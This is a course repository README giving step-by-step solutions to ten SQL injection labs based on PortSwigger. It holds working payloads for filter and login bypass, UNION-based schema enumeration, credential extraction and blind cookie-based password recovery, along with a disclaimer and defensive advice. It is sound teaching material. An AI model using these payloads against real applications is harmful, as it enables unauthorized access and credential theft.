# SQL & NoSQL Injection Labs - Solutions Guide

Welcome! This repository contains comprehensive solutions and walkthroughs for **SQL and NoSQL Injection practical labs** used in **ESI SBA** (École Supérieure d'Informatique - Sidi Bel Abbès) web security courses.

## 📚 About

These labs are based on the renowned **PortSwigger Web Security Academy** materials and have been adapted for educational purposes. This guide provides detailed explanations, payloads, and step-by-step solutions to help students understand SQL injection techniques and defense mechanisms.

## ⚠️ Disclaimer

**For Educational Purposes Only**

This repository is intended solely for educational and ethical learning purposes. The techniques demonstrated should only be used in:
- Authorized lab environments
- Your own applications with explicit permission
- Bug bounty programs with proper authorization
- Controlled educational settings

Unauthorized testing on systems you don't own or have permission to test is illegal and unethical.

## 🎯 Learning Objectives

By working through these labs, you will learn:
- Basic SQL injection techniques (UNION-based, Boolean-based, Time-based)
- Authentication bypass methods
- Database enumeration and information extraction
- Blind SQL injection techniques
- NoSQL injection vulnerabilities
- Defense mechanisms and secure coding practices

## 📖 Table of Contents
- [Lab 01: Basic OR-based SQL Injection](#lab-01-basic-or-based-sql-injection)
- [Lab 02: Authentication Bypass](#lab-02-authentication-bypass)
- [Lab 03: Determining Number of Columns](#lab-03-determining-number-of-columns)
- [Lab 04: Extracting Hidden Table Data](#lab-04-extracting-hidden-table-data)
- [Lab 05: Oracle Database Enumeration](#lab-05-oracle-database-enumeration)
- [Lab 06: Multi-Column Retrieval](#lab-06-multi-column-retrieval)
- [Lab 07: Finding Text Columns](#lab-07-finding-text-columns)
- [Lab 08: Stealing Admin Password](#lab-08-stealing-admin-password)
- [Lab 09: Concatenation Attack](#lab-09-concatenation-attack)
- [Lab 10: Blind SQL Injection with Conditional Responses](#lab-10-blind-sql-injection-with-conditional-responses)

---

## Lab 01: Basic OR-based SQL Injection

### Objective
Bypass filters to display all products including hidden ones.

### Payload
**Full URL with Payload (# must be %23 in browser):**
```
http://localhost:5000/?category=' OR 1=1 %23
```

### Explanation
- The single quote (`'`) closes the category parameter
- `OR 1=1` makes the condition always true
- `#` comments out the remaining SQL query, including the `released = 1` check
- This displays all products, including hidden ones

### Screenshot
![Lab 01 - SQL Injection showing all products](images/lab01.png)

---

## Lab 02: Authentication Bypass

### Objective
Bypass login authentication using SQL injection.

### Payload
**Login Form Payload:**
```
Username: administrator' #
Password: anything
```

### SQL Query Result
```sql
SELECT * FROM users WHERE username = 'administrator' #' AND password = 'anything'
```

### Alternative Payloads
```
Username: administrator'--
Username: administrator' OR 1=1 #
Username: ' OR username='administrator' #
```

### Explanation
The `#` character comments out the password check in the SQL query, allowing login as administrator without knowing the password. The single quote closes the username string, then `#` makes everything after it a comment.

---

## Lab 03: Determining Number of Columns

### Objective
Determine the number of columns returned by the SQL query using UNION SELECT.

### Payload
**Full URL with Payload (URL-encoded # as %23):**
```
http://localhost:5000/?category=' UNION SELECT NULL,NULL %23
```

### Explanation
Tests how many columns the query returns. Two NULLs work without error, confirming the query has **2 columns**.

### Screenshots
**Testing with 3 NULLs (fails):**

![Lab 03 - Testing with 3 columns](images/image.png)

**Testing with 2 NULLs (success):**

![Lab 03 - Testing with 2 columns confirms the query returns 2 columns](images/image-1.png)

---

## Lab 04: Extracting Hidden Table Data

### Objective
Enumerate database schema to find and extract data from a hidden users table.

### Step 1: List Table Names
**Payload:**
```
http://localhost:5000/?category=All' UNION SELECT table_name, NULL FROM information_schema.columns -- -
```

![Lab 04 - Enumerating table names](images/image-3.png)

**Result:** Found hidden table `users_x9d2k`

### Step 2: Get Column Names
**Payload:**
```
http://localhost:5000/?category=All' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='users_x9d2k'-- -
```

![Lab 04 - Enumerating column names](images/image-4.png)

**Result:** Found columns `username_u8s1` and `password_p4w9`

### Step 3: Extract User Credentials
**Payload:**
```
http://localhost:5000/?category=All' UNION SELECT username_u8s1, password_p4w9 FROM users_x9d2k-- -
```

![Lab 04 - Extracting user credentials from hidden table](images/image-2.png)

---

## Lab 05: Oracle Database Enumeration

### Objective
Extract user credentials from an Oracle database using Oracle-specific system tables.

### Step 1: Find Tables
**Payload:**
```
/?category='+UNION+SELECT+table_name,NULL+FROM+all_tables+%23
```

![Lab 05 - Listing tables using all_tables](images/image-5.png)

**Result:** Found table `USERS_Z9Y1`

### Step 2: Find Columns
**Payload:**
```
category='UNION SELECT column_name,NULL from all_tab_columns WHERE table_name='USERS_Z9Y1' #
```

![Lab 05 - Listing columns using all_tab_columns](images/image-6.png)

**Result:** Found columns `USERNAME_A1` and `PASSWORD_B2`

### Step 3: Extract Data
**Payload:**
```
/?category='UNION SELECT USERNAME_A1,PASSWORD_B2 from USERS_Z9Y1 #
```

![Lab 05 - Extracting credentials from Oracle database](images/image-7.png)

---

## Lab 06: Multi-Column Retrieval

### Objective
Determine the number of columns in the query result set.

### Determining the Number of Columns
After multiple attempts, the correct number of columns was found using this payload:

**Payload:**
```
GET /?category='UNION select NULL,NULL,NULL #
```

### Result
**3 columns** - This is the correct number!

---

## Lab 07: Finding Text Columns

### Objective
Identify which column(s) are compatible with text data by making a specific string appear in the results.

### Challenge
```
Identify which column is compatible with text data by making the following string appear in the results
```

### Step 1: Test First Position
**Payload:**
```
/?category=' UNION SELECT "x7k9p2",NULL,NULL
```

![Lab 07 - Testing first column with text](images/image-9.png)

**Result:** Database error when converting varchar to int - first column is **integer type**

### Step 2: Test Second and Third Positions
**Payloads:**
```
/?category=' UNION SELECT NULL,"x7k9p2",NULL
/?category=' UNION SELECT NULL,NULL,"x7k9p2"
```

![Lab 07 - Testing other columns](images/image-10.png)

**Result:** Error in all cases - possibly NULL gets converted to the string "None" in Python

### Step 3: Use Actual Integers Instead of NULL
**Payload:**
```
/?category=' UNION SELECT 1,"x7k9p2",1 #
```

![Lab 07 - Successfully identifying text column using integers](images/image-11.png)

**Result:** Success! The **second column** accepts text data.

---

## Lab 08: Stealing Admin Password

### Objective
Identify the database type, enumerate schema, and extract administrator credentials.

### Step 1: Identify Database Type
Multiple payloads were tested to determine the database type.

![Lab 08 - Testing database version queries](images/image-12.png)

**Successful Payload (MySQL):**
```
GET /?category='UNION SELECT @@version,NULL # HTTP/1.1
```

![Lab 08 - MySQL version confirmed](images/image-13.png)

**Result:** Database is **MySQL**

### Step 2: Find Column Names
We know the table name is `users`. Now we need to find the column names:

**Payload:**
```
'UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users' #
```

![Lab 08 - Enumerating column names from users table](images/image-14.png)

**Result:** Found columns `username` and `password`

### Step 3: Extract Usernames and Passwords
**Payload:**
```
'UNION SELECT username,password FROM users #
```

![Lab 08 - Extracting administrator credentials](images/image-15.png)

### Step 4: Login with Stolen Credentials
**Result:** Successfully logged in and obtained the flag!

![Lab 08 - Successfully captured the flag](images/image-16.png)

---

## Lab 09: Concatenation Attack

### Objective
Use concatenation to retrieve two text values in one column.

### Step 1: Determine Database Type
Same approach as Lab 08:

**Payload:**
```
/?category='UNION SELECT NULL,@@version #
```

![Lab 09 - Confirming MySQL database](images/image-17.png)

**Result:** Database is **MySQL**

### Step 2: Use CONCAT() to Retrieve Data
MySQL's `CONCAT()` function allows combining multiple columns into one:

**Payload:**
```
'UNION SELECT NULL,CONCAT(username,':',password) FROM users #
```

![Lab 09 - Concatenating username and password](images/image-18.png)

### Step 3: Login and Capture Flag
**Result:** Successfully logged in with stolen credentials and obtained the flag!

![Lab 09 - Successfully captured the flag](images/image-19.png)

---

## Lab 10: Blind SQL Injection with Conditional Responses

### Objective
Use blind SQL injection techniques to extract the administrator password character by character.

### Step 1: Determine Password Length
Test the password length by incrementing the comparison value:

**Payload:**
```
TrackingId=auth_8f93j2k'AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>7)='a' #
```

**Result:** Password length = **8 characters**

### Step 2: Extract Password Character by Character
Use `SUBSTRING()` to compare each character position:

**Payload:**
```
Cookie: TrackingId=auth_8f93j2k' AND (select SUBSTRING(password,1,1) from users where username="administrator")='a' #
```

![Lab 10 - Blind SQL injection bruteforcing password](images/image-21.png)

![Lab 10 - Character-by-character password extraction](images/image-20.png)

### Step 3: Extracted Password
**Full password:**
```
7b439c21
```

### Step 4: Capture Flag
**Result:** Successfully logged in and obtained the flag!

![Lab 10 - Successfully captured the flag](images/image-22.png)

---

## 🔗 Additional Resources

### Learning Materials
- **PortSwigger Web Security Academy**: [https://portswigger.net/web-security](https://portswigger.net/web-security)
- **OWASP SQL Injection Guide**: [https://owasp.org/www-community/attacks/SQL_Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- **SQL Injection Cheat Sheet**: [https://portswigger.net/web-security/sql-injection/cheat-sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)

### Practice Platforms
- **PortSwigger Web Security Academy** - Free online labs
- **HackTheBox** - Real-world penetration testing practice
- **TryHackMe** - Guided cybersecurity learning paths
- **PentesterLab** - Web penetration testing exercises

## 🛡️ Defensive Measures

To protect against SQL injection attacks, developers should:

1. **Use Parameterized Queries** (Prepared Statements)
2. **Implement Input Validation** and sanitization
3. **Apply the Principle of Least Privilege** for database accounts
4. **Use Web Application Firewalls (WAF)**
5. **Keep databases and frameworks up-to-date**
6. **Implement proper error handling** (avoid revealing database structure)
7. **Use ORM frameworks** with built-in protections

## 🤝 Contributing

Found an error or want to add more labs? Contributions are welcome!

1. Fork this repository
2. Create a feature branch (`git checkout -b feature/new-lab`)
3. Commit your changes (`git commit -m 'Add Lab 11 solution'`)
4. Push to the branch (`git push origin feature/new-lab`)
5. Open a Pull Request

## 📝 Credits

- **Labs Source**: Based on [PortSwigger Web Security Academy](https://portswigger.net)
- **Institution**: ESI SBA (École Supérieure d'Informatique - Sidi Bel Abbès)
- **Purpose**: Educational material for web security courses

## 📧 Contact

If you have questions or suggestions, feel free to:
- Open an issue on this repository
- Contribute via pull requests
- Use this as a learning resource for your own cybersecurity journey

## ⭐ Support

If this repository helped you learn SQL injection techniques, consider giving it a star! ⭐

---

**Last Updated**: February 2026  
**License**: Educational Use Only

---

